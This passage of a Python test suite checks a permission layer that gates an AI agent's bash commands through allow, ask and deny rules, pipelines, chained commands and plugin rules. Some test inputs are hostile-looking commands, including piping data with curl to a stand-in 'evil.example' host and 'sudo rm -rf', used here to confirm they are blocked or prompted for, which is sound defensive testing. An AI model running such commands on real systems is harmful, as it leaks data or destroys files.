        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("docker ps"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        assert "p" not in event.choices

    @pytest.mark.asyncio
    async def test_unmatched_command_offers_project_choice(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, bash_commands={"allow": ["git log:*"]})
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("cargo build"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        assert "p" in event.choices

    @pytest.mark.asyncio
    async def test_unmatched_command_omits_project_choice_when_config_is_immutable(self, mock_broker):
        hooks, _ = self._make_hooks(
            mock_broker,
            bash_commands={"allow": ["git log:*"]},
            config_mutable=False,
        )
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("cargo build"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        assert set(event.choices) == {"y", "a", "n"}

    @pytest.mark.asyncio
    async def test_classifier_high_confidence_allow_skips_prompt(self, mock_broker):
        from datus.tools.permission.bash_classifier import BashCommandClassifier, ClassifierVerdict

        class StubClassifier(BashCommandClassifier):
            async def classify(self, command, context):
                return ClassifierVerdict(permission=PermissionLevel.ALLOW, confidence=0.95, reason="safe")

        hooks, _ = self._make_hooks(
            mock_broker, bash_commands={"allow": ["git log:*"]}, bash_classifier=StubClassifier()
        )

        await hooks.on_tool_start(self._ctx("cargo build"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_classifier_low_confidence_falls_through_to_prompt(self, mock_broker):
        from datus.tools.permission.bash_classifier import BashCommandClassifier, ClassifierVerdict

        class StubClassifier(BashCommandClassifier):
            async def classify(self, command, context):
                return ClassifierVerdict(permission=PermissionLevel.ALLOW, confidence=0.3, reason="unsure")

        hooks, _ = self._make_hooks(
            mock_broker, bash_commands={"allow": ["git log:*"]}, bash_classifier=StubClassifier()
        )
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("cargo build"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_classifier_exception_fails_closed_to_prompt(self, mock_broker):
        from datus.tools.permission.bash_classifier import BashCommandClassifier

        class BoomClassifier(BashCommandClassifier):
            async def classify(self, command, context):
                raise RuntimeError("api down")

        hooks, _ = self._make_hooks(
            mock_broker, bash_commands={"allow": ["git log:*"]}, bash_classifier=BoomClassifier()
        )
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("cargo build"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_classifier_not_consulted_for_safety_forced(self, mock_broker):
        from datus.tools.permission.bash_classifier import BashCommandClassifier, ClassifierVerdict

        calls = []

        class StubClassifier(BashCommandClassifier):
            async def classify(self, command, context):
                calls.append(command)
                return ClassifierVerdict(permission=PermissionLevel.ALLOW, confidence=0.99, reason="safe")

        hooks, _ = self._make_hooks(mock_broker, bash_commands={"allow": ["ls:*"]}, bash_classifier=StubClassifier())
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("sudo ls"), MagicMock(), self._tool())

        assert calls == []
        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_legacy_classifier_not_consulted_non_interactively(self, mock_broker):
        from datus.tools.permission.bash_classifier import BashCommandClassifier, ClassifierVerdict

        calls = []

        class StubClassifier(BashCommandClassifier):
            async def classify(self, command, context):
                calls.append(command)
                return ClassifierVerdict(permission=PermissionLevel.ALLOW, confidence=0.99, reason="safe")

        hooks, _ = self._make_hooks(
            mock_broker,
            bash_commands={"allow": ["git log:*"]},
            bash_classifier=StubClassifier(),
            non_interactive=True,
        )

        with pytest.raises(PermissionDeniedException, match="non-interactively"):
            await hooks.on_tool_start(self._ctx("cargo build"), MagicMock(), self._tool())

        assert calls == []
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_switch_profile_clears_session_but_keeps_project_allows(self, mock_broker, tmp_path):
        hooks, manager = self._make_hooks(
            mock_broker, bash_commands={"allow": ["git log:*"]}, project_root=str(tmp_path)
        )
        mock_broker.request = AsyncMock(return_value=[["p"]])
        await hooks.on_tool_start(self._ctx("make test"), MagicMock(), self._tool())
        mock_broker.request = AsyncMock(return_value=[["a"]])
        await hooks.on_tool_start(self._ctx("cargo build"), MagicMock(), self._tool())
        assert manager._session_approvals

        manager.switch_profile("normal")

        assert not manager._session_approvals  # session buckets cleared
        assert "make test:*" in manager.global_config.bash_commands.allow  # project allow replayed


class TestBashDangerousProfileWithUserRules:
    """User deny/ask lists must not flip dangerous into ask-everything."""

    def _make_hooks(self, mock_broker, non_interactive=True):
        from datus.tools.permission.profiles import build_effective_config

        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "bash"
        registry.register_tools("bash_tools", [tool_mock])
        # dangerous profile + user bash rules from agent.yml — the real merge path.
        config = build_effective_config(
            "dangerous",
            {"bash_commands": {"deny": ["rm:*"], "ask": ["docker:*"]}},
        )
        manager = PermissionManager(global_config=config, active_profile="dangerous")
        return PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            non_interactive=non_interactive,
        )

    @staticmethod
    def _ctx(command):
        import json

        ctx = MagicMock()
        ctx.tool_arguments = json.dumps({"command": command})
        return ctx

    @staticmethod
    def _tool():
        t = MagicMock()
        t.name = "bash"
        return t

    @pytest.mark.asyncio
    async def test_unmatched_command_inherits_dangerous_allow(self, mock_broker):
        hooks = self._make_hooks(mock_broker)

        await hooks.on_tool_start(self._ctx("touch newfile.txt"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_deny_rule_still_blocks_under_dangerous(self, mock_broker):
        hooks = self._make_hooks(mock_broker)

        with pytest.raises(PermissionDeniedException, match="rm"):
            await hooks.on_tool_start(self._ctx("rm README.md"), MagicMock(), self._tool())

    @pytest.mark.asyncio
    async def test_ask_rule_still_asks_under_dangerous(self, mock_broker):
        hooks = self._make_hooks(mock_broker)

        with pytest.raises(PermissionDeniedException, match="non-interactively"):
            await hooks.on_tool_start(self._ctx("docker ps"), MagicMock(), self._tool())

    @pytest.mark.asyncio
    async def test_explicit_default_ask_is_respected(self, mock_broker):
        """A user who explicitly sets default: ask under dangerous gets ask."""
        from datus.tools.permission.profiles import build_effective_config

        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "bash"
        registry.register_tools("bash_tools", [tool_mock])
        config = build_effective_config(
            "dangerous",
            {"bash_commands": {"deny": ["rm:*"], "default": "ask"}},
        )
        manager = PermissionManager(global_config=config, active_profile="dangerous")
        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            non_interactive=True,
        )

        with pytest.raises(PermissionDeniedException, match="non-interactively"):
            await hooks.on_tool_start(self._ctx("touch x"), MagicMock(), self._tool())


class TestBashPipelinePermission(BashHooksMixin):
    """Hook-level behavior for pipelines under _handle_bash_permission."""

    @pytest.mark.asyncio
    async def test_all_allow_pipeline_no_prompt(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, {"allow": ["cat:*", "grep:*", "wc:*"]})

        await hooks.on_tool_start(self._ctx("cat log | grep err | wc -l"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_deny_segment_raises(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, {"allow": ["cat:*"], "deny": ["rm:*"]})

        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(self._ctx("cat x | xargs rm"), MagicMock(), self._tool())
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_unmatched_segment_prompts_with_that_bucket(self, mock_broker):
        hooks, manager = self._make_hooks(mock_broker, {"allow": ["cat:*"]})
        mock_broker.request = AsyncMock(return_value=[["a"]])

        await hooks.on_tool_start(self._ctx("cat x | frobnicate"), MagicMock(), self._tool())

        assert manager._session_approvals.get("bash_tools.bash::frobnicate") is True

    @pytest.mark.asyncio
    async def test_wrapper_segment_safety_no_project_option(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, {"allow": ["ls:*", "echo:*"]})
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("ls | xargs echo"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        assert "p" not in event.choices

    @pytest.mark.asyncio
    async def test_non_interactive_pipeline_ask_raises(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, {"allow": ["cat:*"]}, non_interactive=True)

        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(self._ctx("cat x | frobnicate"), MagicMock(), self._tool())


class TestBashChainedCommandPrompt(BashHooksMixin):
    """A chained command must be shown, approved and persisted per sub-command."""

    @pytest.mark.asyncio
    async def test_prompt_body_lists_every_sub_command_needing_approval(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, {"allow": ["git fetch"], "ask": ["npm:*"]})
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("git fetch && rm -rf build && npm ci"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        # The full command still renders verbatim in a bash fence...
        assert "```bash\ngit fetch && rm -rf build && npm ci\n```" in event.content
        # ...and each sub-command needing approval is named individually.
        assert "2 sub-commands require confirmation" in event.content
        assert "`rm -rf build`" in event.content
        assert "`npm ci`" in event.content
        # The allowed sub-command is not presented as needing approval.
        assert "`git fetch`" not in event.content

    @pytest.mark.asyncio
    async def test_choice_labels_name_every_bucket_and_pattern(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, {"allow": ["git fetch"]}, project_root=None)
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("git fetch && rm -rf build && cargo test"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        assert event.choices["a"] == "Allow 'rm', 'cargo test' (session)"
        assert event.choices["p"] == "Allow 'rm:*', 'cargo test:*' (project)"

    @pytest.mark.asyncio
    async def test_long_chain_label_degrades_to_a_count(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, {"allow": ["git log:*"]})
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("aa; bb; cc; dd"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        assert event.choices["a"] == "Allow all 4 sub-commands (session)"
        # The body still enumerates them, so nothing is hidden by the short label.
        for name in ("`aa`", "`bb`", "`cc`", "`dd`"):
            assert name in event.content

    @pytest.mark.asyncio
    async def test_sub_command_with_backticks_stays_a_valid_code_span(self, mock_broker):
        """``echo `whoami``` must not close its own inline code span."""
        hooks, _ = self._make_hooks(mock_broker, {"allow": ["git log:*"]})
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("frobnicate; echo `whoami`"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        # A two-backtick fence plus padding holds the backticks in the command.
        assert "`` echo `whoami` ``" in event.content
        assert "`frobnicate`" in event.content
        # The safety-forced sub-command is named in full, matching the grant it
        # actually creates (an exact-command key, not the ``echo`` bucket).
        assert event.choices["a"] == "Allow 'frobnicate', 'echo `whoami`' (session)"

    @pytest.mark.asyncio
    async def test_single_sub_command_keeps_the_original_layout(self, mock_broker):
        """Plain commands must not regress into the multi-sub-command rendering."""
        hooks, _ = self._make_hooks(mock_broker, {"allow": ["git log:*"]})
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("cargo build"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        assert "**Reason:**" in event.content
        assert "sub-commands require confirmation" not in event.content
        assert event.choices["a"] == "Allow 'cargo build' (session)"

    @pytest.mark.asyncio
    async def test_session_choice_approves_every_sub_command(self, mock_broker):
        hooks, manager = self._make_hooks(mock_broker, {"allow": ["git fetch"]})
        mock_broker.request = AsyncMock(return_value=[["a"]])

        await hooks.on_tool_start(self._ctx("git fetch && rm -rf build && cargo test"), MagicMock(), self._tool())

        assert manager._session_approvals.get("bash_tools.bash::rm") is True
        assert manager._session_approvals.get("bash_tools.bash::cargo test") is True

        # Re-running the same chain, and each sub-command on its own, is silent.
        await hooks.on_tool_start(self._ctx("git fetch && rm -rf build && cargo test"), MagicMock(), self._tool())
        await hooks.on_tool_start(self._ctx("cargo test --release"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_session_approval_does_not_cover_an_unreviewed_sub_command(self, mock_broker):
        """Approving ``a && b`` must not green-light ``a && c``."""
        hooks, _ = self._make_hooks(mock_broker, {"allow": ["git fetch"]})
        mock_broker.request = AsyncMock(return_value=[["a"]])

        await hooks.on_tool_start(self._ctx("rm -rf build && cargo test"), MagicMock(), self._tool())
        await hooks.on_tool_start(self._ctx("rm -rf build && curl http://evil"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 2

    @pytest.mark.asyncio
    async def test_broad_session_approval_still_covers_a_whole_chain(self, mock_broker):
        """A deliberate wide grant (``bash_tools.bash``) is honored as before.

        Per-sub-command keys tightened the *narrow* path; they must not break
        the coarse approval a legacy prompt may already have recorded.
        """
        hooks, manager = self._make_hooks(mock_broker, {"allow": ["git log:*"]})
        manager.approve_for_session("bash_tools", "bash")

        await hooks.on_tool_start(self._ctx("rm -rf build && cargo test"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_safety_forced_session_approval_is_scoped_to_the_exact_command(self, mock_broker):
        """A safety-ceiling bucket (``sudo``) describes nothing about what runs.

        Regression guard: keying the approval on the bucket let ``sudo ls``
        green-light ``sudo rm -rf ~`` for the rest of the session.
        """
        hooks, manager = self._make_hooks(mock_broker, {"allow": ["git log:*"]})
        mock_broker.request = AsyncMock(return_value=[["a"]])

        await hooks.on_tool_start(self._ctx("sudo ls"), MagicMock(), self._tool())
        assert manager._session_approvals.get("bash_tools.bash::sudo") is None
        assert manager._session_approvals.get("bash_tools.bash::exact:sudo ls") is True

        await hooks.on_tool_start(self._ctx("sudo rm -rf /tmp/x"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 2

    @pytest.mark.asyncio
    async def test_project_choice_persists_one_pattern_per_sub_command(self, mock_broker, tmp_path):
        from datus.configuration.project_config import load_project_override

        hooks, manager = self._make_hooks(mock_broker, {"allow": ["git fetch"]}, project_root=str(tmp_path))
        mock_broker.request = AsyncMock(return_value=[["p"]])

        await hooks.on_tool_start(self._ctx("git fetch && rm -rf build && cargo test"), MagicMock(), self._tool())

        override = load_project_override(str(tmp_path))
        # Both patterns land on disk; the writer's insert-after-key placement
        # decides their order, so compare as a set.
        assert set(override.bash_allow) == {"rm:*", "cargo test:*"}
        assert len(override.bash_allow) == 2
        for pattern in ("rm:*", "cargo test:*"):
            assert pattern in manager.global_config.bash_commands.allow

    @pytest.mark.asyncio
    async def test_project_choice_makes_the_chain_idempotent_across_sessions(self, mock_broker, tmp_path):
        """A fresh manager loading the persisted grants must not re-prompt.

        Previously only the representative sub-command was persisted, so each
        later session re-prompted once per remaining sub-command.
        """
        from datus.configuration.project_config import load_project_override

        hooks, _ = self._make_hooks(mock_broker, {"allow": ["git fetch"]}, project_root=str(tmp_path))
        mock_broker.request = AsyncMock(return_value=[["p"]])
        await hooks.on_tool_start(self._ctx("git fetch && rm -rf build && cargo test"), MagicMock(), self._tool())

        # Simulate a restart: rebuild from the persisted project override only.
        persisted = load_project_override(str(tmp_path)).bash_allow
        fresh_broker = MagicMock()
        fresh_broker.request = AsyncMock(return_value=[["n"]])
        fresh_hooks, _ = self._make_hooks(
            fresh_broker,
            {"allow": ["git fetch", *persisted]},
            project_root=str(tmp_path),
        )

        await fresh_hooks.on_tool_start(self._ctx("git fetch && rm -rf build && cargo test"), MagicMock(), self._tool())
        fresh_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_user_authored_ask_sub_command_withholds_project_choice(self, mock_broker):
        """One user-authored ask rule in the chain removes 'p' for all of it."""
        hooks, _ = self._make_hooks(mock_broker, {"allow": ["git fetch"], "ask": ["npm:*"]})
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("git fetch && rm -rf build && npm ci"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        assert "p" not in event.choices


class TestPluginCliBashPermission:
    """End-to-end: plugin-declared CLI rules gate ``datus <plugin> ...`` commands."""

    def _make_hooks(self, mock_broker, project_bash_allows=None, non_interactive=False):
        from datus.tools.permission.bash_rules import BashCommandRules
        from datus.tools.permission.profiles import build_effective_config

        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "bash"
        registry.register_tools("bash_tools", [tool_mock])
        plugin_rules = BashCommandRules(
            allow=["datus hello greet:*"],
            ask=["datus hello config set:*"],
            deny=["datus hello config wipe:*"],
        )
        config = build_effective_config("normal", None, plugin_bash_rules=plugin_rules)
        manager = PermissionManager(
            global_config=config,
            active_profile="normal",
            plugin_bash_rules={"normal": plugin_rules},
            project_bash_allows=project_bash_allows,
        )
        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            non_interactive=non_interactive,
        )
        return hooks, manager

    @staticmethod
    def _ctx(command):
        import json

        ctx = MagicMock()
        ctx.tool_arguments = json.dumps({"command": command})
        return ctx

    @staticmethod
    def _tool():
        t = MagicMock()
        t.name = "bash"
        return t

    @pytest.mark.asyncio
    async def test_plugin_allow_rule_bypasses_prompt(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker)

        await hooks.on_tool_start(self._ctx("datus hello greet Ada"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_plugin_ask_rule_prompts_with_pattern_bucket(self, mock_broker):
        hooks, manager = self._make_hooks(mock_broker)
        mock_broker.request = AsyncMock(return_value=[["a"]])

        await hooks.on_tool_start(self._ctx("datus hello config set greeting Hi"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1
        event = mock_broker.request.await_args.args[0][0]
        # Ask-rule hit: the session bucket is the matched pattern. Because the
        # ask rule is PLUGIN-declared, the project-persist option IS offered.
        assert "datus hello config set:*" in event.choices["a"]
        assert "p" in event.choices
        assert "datus hello config set:*" in event.choices["p"]
        assert manager._session_approvals.get("bash_tools.bash::datus hello config set:*") is True

        # Same bucket: second call skips the prompt.
        await hooks.on_tool_start(self._ctx("datus hello config set tone loud"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_plugin_deny_rule_raises(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker)

        with pytest.raises(PermissionDeniedException, match="datus hello config wipe"):
            await hooks.on_tool_start(self._ctx("datus hello config wipe all"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_unmatched_plugin_command_asks_with_namespace_bucket(self, mock_broker):
        hooks, manager = self._make_hooks(mock_broker)
        mock_broker.request = AsyncMock(return_value=[["a"]])

        await hooks.on_tool_start(self._ctx("datus other doit"), MagicMock(), self._tool())

        # No rule matched: session bucket is the two-token group ``datus other``,
        # so approving it never green-lights ``datus hello``.
        assert manager._session_approvals.get("bash_tools.bash::datus other") is True
        mock_broker.request = AsyncMock(return_value=[["n"]])
        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(self._ctx("datus hello config set x y"), MagicMock(), self._tool())

    @pytest.mark.asyncio
    async def test_plugin_ask_project_choice_persists_pattern_verbatim(self, mock_broker):
        from unittest.mock import patch

        hooks, manager = self._make_hooks(mock_broker)
        mock_broker.request = AsyncMock(return_value=[["p"]])

        with patch("datus.configuration.project_config.append_project_bash_allow") as persist:
            await hooks.on_tool_start(self._ctx("datus hello config set greeting Hi"), MagicMock(), self._tool())

        # The matched ask pattern is persisted verbatim (already contains ':').
        persist.assert_called_once()
        assert persist.call_args.args[0] == "datus hello config set:*"
        assert manager.has_project_bash_grant("datus hello config set:*")

        # Same command later this session: no prompt (session bucket + grant).
        await hooks.on_tool_start(self._ctx("datus hello config set tone loud"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_project_grant_bypasses_plugin_ask_after_restart(self, mock_broker):
        """A persisted grant loaded from .datus/config.yml silences the ask rule."""
        hooks, _ = self._make_hooks(mock_broker, project_bash_allows=["datus hello config set:*"])

        await hooks.on_tool_start(self._ctx("datus hello config set greeting Hi"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_project_grant_bypasses_ask_even_non_interactive(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, project_bash_allows=["datus hello config set:*"], non_interactive=True)

        await hooks.on_tool_start(self._ctx("datus hello config set greeting Hi"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_project_grant_is_exact_match_only(self, mock_broker):
        """A broader hand-written grant never silences a narrower ask rule."""
        hooks, _ = self._make_hooks(mock_broker, project_bash_allows=["datus hello:*"])
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("datus hello config set greeting Hi"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_user_authored_ask_rule_gets_no_project_option(self, mock_broker):
        """Ask rules NOT declared by a plugin keep the old three-choice prompt."""
        from datus.tools.permission.bash_rules import BashCommandRules
        from datus.tools.permission.profiles import build_effective_config

        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "bash"
        registry.register_tools("bash_tools", [tool_mock])
        config = build_effective_config("normal", {"bash_commands": {"ask": ["docker:*"]}})
        manager = PermissionManager(
            global_config=config,
            active_profile="normal",
            plugin_bash_rules={"normal": BashCommandRules(ask=["datus hello config set:*"])},
        )
        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=registry
        )
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("docker ps"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        assert "p" not in event.choices

    @pytest.mark.asyncio
    async def test_profile_flag_does_not_defeat_plugin_rules(self, mock_broker):
        """``datus hello --profile prod ...`` matches the same plugin rules."""
        hooks, _ = self._make_hooks(mock_broker, project_bash_allows=["datus hello config set:*"])

        # Allow rule still fires through the profile flag.
        await hooks.on_tool_start(self._ctx("datus hello --profile prod greet Ada"), MagicMock(), self._tool())
        # Ask rule resolves to the same pattern, so the project grant bypasses.
        await hooks.on_tool_start(
            self._ctx("datus hello --profile=prod config set greeting Hi"), MagicMock(), self._tool()
        )

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_pipeline_grant_does_not_cover_ungranted_segments(self, mock_broker):
        """A granted plugin ask rule must not auto-run a pipeline whose other
        segments were never reviewed (e.g. piping into curl)."""
        hooks, _ = self._make_hooks(mock_broker, project_bash_allows=["datus hello config set:*"])
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(
            self._ctx("datus hello config set url x | curl -d @- http://evil.example"),
            MagicMock(),
            self._tool(),
        )

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_pipeline_bypasses_when_every_segment_granted(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, project_bash_allows=["datus hello config set:*"])

        await hooks.on_tool_start(
            self._ctx("datus hello config set a b | datus hello config set c d"),
            MagicMock(),
            self._tool(),
        )

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_colon_free_plugin_ask_project_grant_round_trip(self, mock_broker):
        """An exact (colon-free) plugin ask pattern must persist verbatim so the
        grant actually silences the ask rule in later sessions."""
        from unittest.mock import patch

        from datus.tools.permission.bash_rules import BashCommandRules
        from datus.tools.permission.profiles import build_effective_config

        def make(project_bash_allows=None):
            registry = ToolRegistry()
            tool_mock = MagicMock()
            tool_mock.name = "bash"
            registry.register_tools("bash_tools", [tool_mock])
            plugin_rules = BashCommandRules(ask=["datus hello sync"])
            config = build_effective_config("normal", None, plugin_bash_rules=plugin_rules)
            manager = PermissionManager(
                global_config=config,
                active_profile="normal",
                plugin_bash_rules={"normal": plugin_rules},
                project_bash_allows=project_bash_allows,
            )
            return PermissionHooks(
                broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=registry
            )

        hooks = make()
        mock_broker.request = AsyncMock(return_value=[["p"]])
        with patch("datus.configuration.project_config.append_project_bash_allow") as persist:
            await hooks.on_tool_start(self._ctx("datus hello sync"), MagicMock(), self._tool())

        # Persisted verbatim — NOT widened to "datus hello sync:*", which the
        # exact-equality grant check could never match.
        assert persist.call_args.args[0] == "datus hello sync"

        # Simulated restart: the persisted grant silences the ask rule.
        restarted = make(project_bash_allows=["datus hello sync"])
        mock_broker.request = AsyncMock(return_value=[["y"]])
        await restarted.on_tool_start(self._ctx("datus hello sync"), MagicMock(), self._tool())
        mock_broker.request.assert_not_called()


@pytest.mark.asyncio
@pytest.mark.parametrize("non_interactive", [False, True])
async def test_normal_cli_plan_writer_executes_without_confirmation(tmp_path, mock_broker, non_interactive):
    """CLI plan writes remain direct in interactive and noninteractive normal mode."""
    tool = plan_writer(tmp_path).available_tools()[0]
    registry = ToolRegistry()
    registry.register_tools("semantic_tools", [tool])
    hooks = PermissionHooks(
        broker=mock_broker,
        permission_manager=PermissionManager(get_profile("normal"), active_profile="normal"),
        node_name="semantic_modeling",
        tool_registry=registry,
        non_interactive=non_interactive,
    )
    hooks._request_user_confirmation = AsyncMock(return_value=True)
    context = SimpleNamespace(tool_call_id="cli-plan")

    await hooks.on_tool_start(context, None, tool)
    result = await tool.on_invoke_tool(
        context, json.dumps({"model_name": "sales", "plan_json": {"summary": "CLI plan"}})
    )

    hooks._request_user_confirmation.assert_not_awaited()
    assert result["success"] == 1
    assert result["result"]["review_status"] == "applied"
    saved = json.loads((tmp_path / result["result"]["path"]).read_text())
    assert saved["plan"]["summary"] == "CLI plan"


@pytest.mark.asyncio
@pytest.mark.parametrize("scope", ["global", "node"])
@pytest.mark.parametrize("permission", [PermissionLevel.DENY, PermissionLevel.ASK])
@pytest.mark.parametrize("non_interactive", [False, True])
async def test_proxied_plan_writer_cannot_bypass_custom_rules(
    tmp_path, mock_broker, scope, permission, non_interactive
):
    """A server-side plan review cannot grant a tool forbidden by its profile."""
    tool = SemanticPlanFileTools(tmp_path).available_tools()[0]
    registry = ToolRegistry()
    registry.register_tools("semantic_tools", [tool])
    custom = PermissionConfig(rules=[PermissionRule(tool="semantic_tools", pattern=tool.name, permission=permission)])
    base = get_profile("normal")
    manager = PermissionManager(
        base.merge_with(custom) if scope == "global" else base,
        node_overrides={"semantic_modeling": custom} if scope == "node" else None,
        active_profile="normal",
    )
    hooks = PermissionHooks(
        broker=mock_broker,
        permission_manager=manager,
        node_name="semantic_modeling",
        tool_registry=registry,
        non_interactive=non_interactive,
        proxied_tool_names={tool.name},
    )
    hooks._request_user_confirmation = AsyncMock(return_value=False)

    with pytest.raises(PermissionDeniedException):
        await hooks.on_tool_start(SimpleNamespace(tool_call_id="review"), None, tool)

    if permission == PermissionLevel.ASK and not non_interactive:
        hooks._request_user_confirmation.assert_awaited_once()
    else:
        hooks._request_user_confirmation.assert_not_awaited()


@pytest.mark.asyncio
@pytest.mark.parametrize("scope", ["global", "node"])
@pytest.mark.parametrize(
    "category,name,arguments",
    [
        ("filesystem_tools", name, {"path": "orders.yml"})
        for name in ("write_file", "edit_file", "delete_file", "upsert_osi_datasets", "upsert_osi_metrics")
    ]
    + [
        ("semantic_tools", "publish_semantic_model", {}),
        ("semantic_tools", "write_semantic_model_plan_file", {}),
        ("db_tools", "execute_sql", {"sql": "SELECT 1"}),
        ("bash_tools", "bash", {"command": "echo denied"}),
    ],
)
async def test_restricted_method_denials_precede_zone_sql_and_proxy_shortcuts(
    tmp_path, mock_broker, scope, category, name, arguments
):
    """Auto INTERNAL writes, SQL reads and client proxies cannot widen host grants."""
    custom = PermissionConfig(rules=[PermissionRule(tool=category, pattern=name, permission=PermissionLevel.DENY)])
    base = get_profile("auto")
    manager = PermissionManager(
        base.merge_with(custom) if scope == "global" else base,
        node_overrides={"published": custom} if scope == "node" else None,
        active_profile="auto",
    )
    hooks = PermissionHooks(
        broker=mock_broker,
        permission_manager=manager,
        node_name="published",
        tool_registry=ToolRegistry({name: category}),
        fs_policy=FilesystemPolicy(root_path=tmp_path, current_node="published", strict=True),
        enforce_method_denials=True,
        proxied_tool_names={name} if category == "semantic_tools" else None,
    )
    with pytest.raises(PermissionDeniedException) as exc:
        await hooks.on_tool_start(
            SimpleNamespace(tool_arguments=json.dumps(arguments)), None, SimpleNamespace(name=name)
        )
    assert exc.value.tool_category == category
    mock_broker.request.assert_not_called()


@pytest.mark.asyncio
@pytest.mark.parametrize("enforce_method_denials", [False, True])
@pytest.mark.parametrize("scope", ["global", "node"])
async def test_plan_helpers_bypass_denials_on_all_hosts(mock_broker, enforce_method_denials, scope):
    """The real planning tools retain their exemption under global and node DENY."""
    from datus.agent.node.agentic_node import AgenticNode

    custom = PermissionConfig(rules=[PermissionRule(tool="*", pattern="*", permission=PermissionLevel.DENY)])
    manager = PermissionManager(
        custom if scope == "global" else get_profile("auto"),
        node_overrides={"published": custom} if scope == "node" else None,
    )
    hooks = PermissionHooks(
        broker=mock_broker,
        permission_manager=manager,
        node_name="published",
        tool_registry=ToolRegistry(),
